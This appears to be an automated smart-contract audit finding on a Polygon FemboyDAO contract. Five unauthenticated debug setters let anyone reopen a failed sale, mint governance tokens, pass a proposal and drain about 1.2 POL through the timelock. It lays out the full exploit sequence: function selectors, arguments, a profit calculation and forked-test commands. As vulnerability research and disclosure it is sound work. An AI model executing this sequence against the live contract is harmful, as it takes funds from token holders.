# FemboyDAO — Polygon FemErecter unauthenticated debug setters + governance takeover drain 1.2 POL

- **Target:** `femboydao` (FemboyDAO), DefiLlama category `Services`, primary track `services-tools`, queue/audit rank 2778, wave 56 agent 15. No EX number assigned (parent assigns).
- **Chains:** Polygon (chain id 137) primary exploit at pinned block **99895932**; Ethereum mainnet (chain id 1) pinned block **26736149** (same bug absent).
- **Vulnerable contract:** Polygon FemErecter `0x0e71c6F851C03d0a920097c66d704F6cAC0AAe66` — unverified source, runtime **3,257 bytes** keccak `0x607287b3c6d8abb0fe509e2b2fd8231adbd150af3d675675f524bda11e234635`, non-proxy (EIP-1967 impl slot 0), owner Timelock `0xd61393A01B1327047dde3027DcEa0B33599d81Dd`, balance **1,200,000,000,000,000,000 wei POL (1.2 POL)** at pin.
- **Connected Polygon governance family:** Fem `0x0f539d2d606a88895020De69E6CE32669f7Adcb2` (1.2 FEM supply, owner FemErecter; holders `0xb42aFe0D...` 1.0 FEM and `0x7e388444...` 0.2 FEM), GovernessActivator `0xFf994Ed48952BC9221bEe1e278c1bCA39443CC7C`, Governess `0xdEAd563D89986F0409d216C0F14Ebe4a00A223B1`, TimelockController `0xd61393A01B1327047dde3027DcEa0B33599d81Dd` (minDelay 172800s; `EXECUTOR_ROLE` open to `address(0)`), Debug helper `0xC6aC8a9e11ecDe983D124892F7C0553a972B4444`.
- **Ethereum mainnet counterpart (not vulnerable):** FemErecter `0x914a4bC879567fEcde2dC81F495a5d8d68187671` — verified immutable-source runtime 3,605 bytes keccak `0x9793da17677cbb88df1e4e440a282d9944d26ad6b320f4d49ac7cd80cd0529d8`, `state()=SUCCESS(3)`, `ethClaimed=true`, balance 0; all five Polygon setter selectors revert there. Timelock `0xf78A448E464a1fEB693D76c9211D2d03ae488206` has executor role not open; Fem `0xF344B01DA08b142D2466dae9e47E333f22e64588` totalSupply 78.409792866994006 FEM across 153 holders, threshold 0.78409792866994006 FEM vs DEX liquidity only 0.0120325254 FEM.

## Bug
The Polygon FemErecter deployment retains five unauthenticated debug setters that write the sale configuration slots directly (heimdall 0.9.2 decompilation of runtime `0x607287...`; fork selector tests):

| selector | storage slot | effective setter |
|---|---|---|
| `0xc61318bb` | slot 3 | `saleStartTime = arg` |
| `0xb0f12370` | slot 4 | `saleEndTime = arg` |
| `0xb9f08d9b` | slot 5 | `saleDuration = arg` |
| `0x52a4fa6e` | slot 6 | `spendDeadline = arg` |
| `0x2c08e91b` | slot 7 | `minimumEthRaised = arg` |

No `onlyOwner`, no role, no timelock check exists on any of them. On mainnet these variables are `immutable` in the verified source (`FemErecter.sol`) and no setters exist. The Polygon deployment also had a `Debug` helper contract (`0xC6aC...`, created by same deployer `0xb42a...`) whose `setState(uint)` function calls these setters, matching the repo `Debug.tsx` UI; the debug family was left live on mainnet Polygon.

Because `state()` derives PENDING/ACTIVE/FUNDS_PENDING/SUCCESS/FAILURE from those mutable variables plus `ethClaimed` and `address(this).balance`, any caller can move the contract from its expired `FAILURE` state to `ACTIVE` to `FUNDS_PENDING`, mint cheap governance tokens via `deposit`, activate the dormant Governess with a 1% proposal threshold, pass a 4%-quorum proposal with the freshly minted tokens, and execute `claimETH(attacker)` through the timelock to drain the entire 1.2 POL treasury. Mainnet's immutable params + `SUCCESS` state prevent the same sequence.

## Path
1. Pin Polygon block `99895932`: FemErecter balance 1.2 POL; `state()=4 FAILURE`, `ethClaimed=false`, `saleStartTime=1648184015`, `saleEndTime=1649393615`, `saleDuration=1209600`, `spendDeadline=1651985615` (expired), `minimumEthRaised=1199999999999999999`, owner Timelock, devTokenBips 100.
2. Call `0xc61318bb(0)` and `0xb0f12370(block.timestamp + 1 days)` → `state()=1 ACTIVE` (both calls succeed from unprivileged ATTACKER; fuzz 1000/1000 arbitrary caller/value).
3. Call `deposit{value: 0.051 POL}` → mints `51,000,000,000,000,000 wei` FEM (1:1), contract balance becomes `1,251,000,000,000,000,000 wei` POL, totalSupply `1,251,000,000,000,000,000 wei` FEM.
4. Call `fem.delegate(ATTACKER)` → 0.051 FEM delegated votes; voting checkpoint matures next block.
5. Call `0xb0f12370(1)`, `0x2c08e91b(0)`, `0x52a4fa6e(block.timestamp + 100 days)` → balance 1.251 POL >= min 0 and now < deadline while end passed → `state()=2 FUNDS_PENDING`.
6. Call `GovernessActivator.activateGoverness()` (permissionless; only checks `femErecter.state()==FUNDS_PENDING`) → sets Governess proposalThreshold to `12,510,000,000,000,000 wei` (1% of final supply) and switches Governess timelock to TimelockController `0xd613...`.
7. Propose `[FemErecter.claimETH(ATTACKER)]`; roll 1 block (`votingDelay=1`); `castVote(id, 1)` with 51e15 votes > 4% quorum 50,040,000,000,000,000 wei; roll 19,636 blocks (`votingPeriod`); state Succeeded; `queue(...)`; `warp +172800s`; `execute(...)` (timelock EXECUTOR_ROLE open to address(0), Governess executor role).
8. Timelock calls `FemErecter.claimETH(ATTACKER)` as `onlyOwner`: sets `ethClaimed=true`, transfers full `1,251,000,000,000,000,000 wei` POL to ATTACKER, mints `12,510,000,000,000,000 wei` FEM (1% dev) to `0xb42a...`, transfers FEM ownership to Timelock.

## Before/after state (pinned blocks)
- **Before (Polygon block 99895932):** FemErecter balance `1,200,000,000,000,000,000 wei POL`; state FAILURE; ethClaimed false; Fem totalSupply `1,200,000,000,000,000,000 wei`; holders 1.0 + 0.2 FEM; Governess threshold `type(uint256).max`; timelock = activator; Timelock executor open to zero.
- **After fork exploit:** FemErecter balance `0`; ethClaimed `true`; attacker POL delta gross `+1,200,000,000,000,000,000 wei` (deposit 51e15 returned inside 1.251e18 payout); attacker FEM balance `51,000,000,000,000,000 wei`; devAddress FEM `12,510,000,000,000,000 wei`; Fem totalSupply `1,263,510,000,000,000,000 wei`; contract owns 0 POL vs 1.26351 FEM outstanding (1.2 FEM holders now unbacked); attacker net after estimated gas `856501280200000000 wei POL`.
- **Gas/economics at pin:** measured exploit call gas `956726` over 12 calls; intrinsic `12*21,000=252,000` + est calldata `30,000` → est total `1,238,726` gas. Polygon gasPrice snapshot `277.3 gwei` (base fee `250 gwei` at pinned block) → est cost `343,498,719,800,000,000 wei POL` (~$0.0189). Gross pre-gas `1.2 POL` ≈ `$0.0661` at POL `$0.05508`; net after gas `~0.047176 USD` (`856,501,280,200,000,000 wei POL`). Capital needed ≈ `0.051 POL` deposit + `0.3435 POL` gas = `0.3945 POL` (flash-fundable; returned in full + 1.2 POL profit). Time gates: 19,636 blocks voting (~10.9h at 2s/block) + 172,800s timelock = ~2.45 days.

## PoC / reproduction
- Harness: `research/campaigns/remaining-defi-categories/waves/wave_56/work/femboydao/fuzz/`
- Files: `test/FemboyDaoPolygonExploit.t.sol`, `test/FemboyDaoMainnetAudit.t.sol`, `foundry.toml`.
- Command: `cd research/campaigns/remaining-defi-categories/waves/wave_56/work/femboydao/fuzz && forge test --fuzz-runs 1000 -vv`
- Result: **12/12 tests pass**; `test_exploit_unauthenticated_setters_governance_drain` logs fork_block 99895932, initial_contract_balance 1200000000000000000, attacker_deposit 51000000000000000, attacker_final_balance 2200000000000000000, attacker_net_profit 1200000000000000000, total_call_gas_measured 956726; fuzz `testFuzz_setters_unauthenticated_any_caller` 1000/1000; fuzz `testFuzz_exploit_arbitrary_deposit` 1000/1000; mainnet `testFuzz_mainnet_unprivilegedCallsNoValueMovement` 1000/1000; known-positive sweep controls fire; owner-only guards revert; Safe modules empty; Scuffed withdraw fixed saleReceiver; mainnet setter selectors revert.
- CI note: GitHub Actions CI was globally returning `startup_failure` during the audit window (femboydao runs 52527838338, 52527998294; many other wave runs same). Local fallback run under `flock /tmp/phase6-heavy-1.lock` completed in 53.6s test time; log `work/femboydao/local-fallback/fuzz1000.log`.
- Pinned fork RPCs: `https://polygon.gateway.tenderly.co` (block 99895932) and `https://mainnet.gateway.tenderly.co` (block 26736149).

## Risks / limits
- Value is small (~$0.066 gross, ~$0.047 net) and gas price at 277 gwei consumes ~0.343 POL; if Polygon gas rises above ~433 gwei or total tx gas exceeds ~4.3M, net can go negative. At pin it is positive and deterministic; fewer txs via Debug helper may reduce gas.
- Attacker must wait votingPeriod (19,636 blocks) + timelock 172,800s; during that window governance/owner/attacker could be monitored but no admin can cancel without a proposal or pause (none implemented). Polygon Timelock `EXECUTOR_ROLE` open to address(0) allows anyone to execute queued proposal, attacker or third party.
- Mainnet Ethereum deployment is not affected (immutable source, SUCCESS/claimed, balance 0; no setters; timelock executor closed; Safe no modules; DEX FEM liquidity far below threshold). Other target value only dust/role-gated (Timelock 9.879e12 wei ETH; Polygon ScuffedFemboysTEST 0.04 POL fixed saleReceiver; legacy test contracts 0).
- Off-chain hosted frontend/DNS/npm trust not audited/proven and not claimed safe.
- Remediation: remove/guard the five debug setters (onlyOwner/timelock or deploy immutable parameters as mainnet), or migrate treasury out; on Polygon no upgrade path exists so contract must be replaced/migrated.
- PoC is read-only fork simulation; no mainnet transaction broadcast.
